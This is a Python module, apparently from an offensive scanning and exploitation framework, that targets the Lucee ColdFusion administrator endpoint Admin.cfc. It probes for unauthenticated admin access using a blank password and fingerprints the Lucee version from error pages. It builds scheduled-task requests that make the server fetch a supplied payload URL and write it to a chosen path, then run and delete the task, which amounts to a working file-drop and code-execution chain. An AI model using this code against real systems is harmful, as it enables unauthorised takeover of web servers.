#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Lucee Admin.cfc invoke() client (inherit with Http_client)."""

from __future__ import annotations

import html
import json
import re
import secrets
import urllib.parse
import xml.etree.ElementTree as ET
from typing import Any, Dict, Optional, Tuple

from core.framework.base_module import BaseModule


class Lucee_admin_cfc(BaseModule):
    """``class Module(Scanner, Http_client, Lucee_admin_cfc)``."""

    DEFAULT_ADMIN_REL = "/lucee/Admin.cfc"
    VERSION_RE = re.compile(
        r"\bLucee\s+([0-9]+(?:\.[0-9]+)+(?:-[A-Za-z0-9]+)?)\s+Error\b", re.I
    )
    LOCALE_KEY_RE = re.compile(r"^[a-z]{2}(?:[_-][A-Za-z]{2})?$")
    COMMON_LOCALE_KEYS = ("en", "fr", "de", "es", "it", "ja", "zh", "ru")

    @classmethod
    def plain_text(cls, body: str) -> str:
        s = re.sub(r"<style.*?</style>", "", body or "", flags=re.S | re.I)
        s = re.sub(r"<script.*?</script>", "", s, flags=re.S | re.I)
        s = html.unescape(re.sub(r"<[^>]+>", " ", s))
        return re.sub(r"\s+", " ", s).strip()

    @classmethod
    def is_auth_refusal(cls, status: int, body: str) -> bool:
        if status in (401, 403):
            return True
        if status == 500:
            if "nullpointerexception" in (body or "").lower():
                return False
            low = (body or "").lower()
            for marker in (
                "can't access password protected information",
                "no access, password is invalid",
                "error (security)",
                "access is protected",
            ):
                if marker in low:
                    return True
        return False

    @classmethod
    def merge_query_path(cls, path: str, params: dict) -> str:
        if "?" in path:
            base, _, query = path.partition("?")
            q = urllib.parse.parse_qsl(query, keep_blank_values=True)
        else:
            base, q = path, []
        for key, val in params.items():
            q = [(qk, qv) for qk, qv in q if qk.lower() != key.lower()]
            q.append((key, val))
        encoded = urllib.parse.urlencode(q)
        return f"{base}?{encoded}" if encoded else base

    @classmethod
    def _local_tag(cls, elem) -> str:
        tag = elem.tag
        return tag.rsplit("}", 1)[-1] if isinstance(tag, str) and "}" in tag else tag

    @classmethod
    def _locale_pairs_ok(cls, pairs: list) -> bool:
        dmap: Dict[str, Any] = {}
        for k, v in pairs:
            if not isinstance(k, str):
                continue
            dmap[k] = v
        if len(dmap) < 20:
            return False
        good = sum(
            1
            for k, v in dmap.items()
            if cls.LOCALE_KEY_RE.match(k) and isinstance(v, str) and len(v.strip()) >= 3
        )
        common = sum(
            1
            for k in cls.COMMON_LOCALE_KEYS
            if k in dmap and isinstance(dmap[k], str) and len(dmap[k].strip()) >= 2
        )
        return good >= 5 and common >= 4

    @classmethod
    def getlocales_ok(cls, status: int, body: str) -> bool:
        if status != 200:
            return False
        s = (body or "").strip()
        low_s = s.lower()
        if "<!doctype" in low_s or "<!entity" in low_s:
            return False
        if s.startswith("<"):
            try:
                root = ET.fromstring(s)
            except (ET.ParseError, ValueError, RecursionError):
                return False
            if cls._local_tag(root) != "wddxPacket":
                return False
            data_el = None
            for child in root:
                if cls._local_tag(child) == "data":
                    data_el = child
                    break
            if data_el is None:
                return False
            struct_el = None
            for child in data_el:
                if cls._local_tag(child) == "struct":
                    struct_el = child
                    break
            if struct_el is None:
                return False
            pairs = []
            for var_el in struct_el:
                if cls._local_tag(var_el) != "var":
                    continue
                val_str = None
                for sub in var_el:
                    if cls._local_tag(sub) == "string":
                        val_str = sub.text or ""
                        break
                pairs.append((var_el.attrib.get("name", ""), val_str))
            return cls._locale_pairs_ok(pairs)
        if s.startswith("{") and s.endswith("}"):
            try:
                d = json.loads(s)
            except (ValueError, RecursionError):
                return False
            if not isinstance(d, dict):
                return False
            return cls._locale_pairs_ok(list(d.items()))
        return False

    @classmethod
    def version_from_error_body(cls, body: str) -> Optional[str]:
        match = cls.VERSION_RE.search(body or "")
        return match.group(1) if match else None

    @classmethod
    def admin_invoke_parts(cls, admin_path: str, attrs: dict) -> Tuple[str, str]:
        path = cls.merge_query_path(
            admin_path,
            {"method": "invoke", "type": "web", "returnFormat": "json"},
        )
        ac = {"type": "web", "password": " ", "attributeCollection": attrs}
        body = urllib.parse.urlencode(
            {
                "password": " ",
                "argumentCollection": json.dumps(ac, separators=(",", ":")),
            }
        )
        return path, body

    @classmethod
    def schedule_update_attrs(
        cls,
        task: str,
        payload_url: str,
        fname: str,
        write_path: str = "",
    ) -> Dict[str, Any]:
        attrs: Dict[str, Any] = {
            "action": "schedule",
            "scheduleAction": "update",
            "task": task,
            "url": payload_url,
            "startDate": "2099-01-01",
            "startTime": "00:00:00",
            "interval": "once",
            "publish": True,
            "file": fname,
            "requestTimeOut": 15,
        }
        if write_path:
            attrs["path"] = write_path
        return attrs

    @classmethod
    def schedule_run_attrs(cls, task: str) -> Dict[str, Any]:
        return {"action": "schedule", "scheduleAction": "run", "task": task}

    @classmethod
    def schedule_delete_attrs(cls, task: str) -> Dict[str, Any]:
        return {"action": "schedule", "scheduleAction": "delete", "task": task}

    @classmethod
    def admin_directory(cls, admin_cfc_path: str) -> str:
        low = admin_cfc_path.lower()
        idx = low.rfind("/admin.cfc")
        if idx >= 0:
            return admin_cfc_path[: idx + 1]
        return admin_cfc_path.rsplit("/", 1)[0] + "/"

    def lucee_url_prefix(self) -> str:
        return str(getattr(self, "path", None) or "/").rstrip("/")

    def lucee_join_path(self, suffix: str) -> str:
        suffix = suffix if suffix.startswith("/") else f"/{suffix}"
        prefix = self.lucee_url_prefix()
        if prefix and prefix != "/":
            return f"{prefix}{suffix}"
        return suffix

    def lucee_opt_str(self, name: str, default: str = "") -> str:
        raw = getattr(self, name, default)
        if hasattr(raw, "value"):
            raw = raw.value
        return str(raw or default).strip()

    def lucee_admin_rel_path(self) -> str:
        rel = self.lucee_opt_str("admin_path", self.DEFAULT_ADMIN_REL) or self.DEFAULT_ADMIN_REL
        return rel if rel.startswith("/") else f"/{rel}"

    def lucee_timeout_float(self, default: float = 20.0) -> float:
        t = getattr(self, "timeout", default)
        if hasattr(t, "value"):
            t = t.value
        try:
            return max(float(t or default), 2.0)
        except Exception:
            return default

    def lucee_http(
        self,
        method: str,
        path: str,
        data: Optional[str] = None,
        timeout: Optional[float] = None,
    ):
        headers = None
        if data is not None:
            headers = {"Content-Type": "application/x-www-form-urlencoded"}
        kw: Dict[str, Any] = {"allow_redirects": False}
        if timeout is not None:
            kw["timeout"] = timeout
        return self.http_request(method=method, path=path, data=data, headers=headers, **kw)

    def lucee_admin_cfc_path(self) -> str:
        return self.lucee_join_path(self.lucee_admin_rel_path())

    def lucee_admin_invoke(
        self, attrs: dict, timeout: Optional[float] = None
    ) -> Tuple[int, str]:
        path, body = self.admin_invoke_parts(self.lucee_admin_cfc_path(), attrs)
        resp = self.lucee_http("POST", path, data=body, timeout=timeout)
        if not resp:
            return 0, "no HTTP response"
        return int(resp.status_code or 0), resp.text or ""

    def lucee_probe_version_banner(self) -> Optional[str]:
        probe = f"missing-{secrets.token_hex(8)}.cfm"
        resp = self.lucee_http("GET", self.lucee_join_path(probe))
        if not resp:
            return None
        return self.version_from_error_body(resp.text or "")

    def lucee_invoke_getlocales(
        self, timeout: Optional[float] = None
    ) -> Tuple[int, str]:
        return self.lucee_admin_invoke({"action": "getlocales"}, timeout=timeout)

    def lucee_getlocales_unauthenticated(self, timeout: Optional[float] = None) -> bool:
        status, body = self.lucee_invoke_getlocales(timeout=timeout)
        if status in (400, 401, 403, 404) or self.is_auth_refusal(status, body):
            return False
        return self.getlocales_ok(status, body)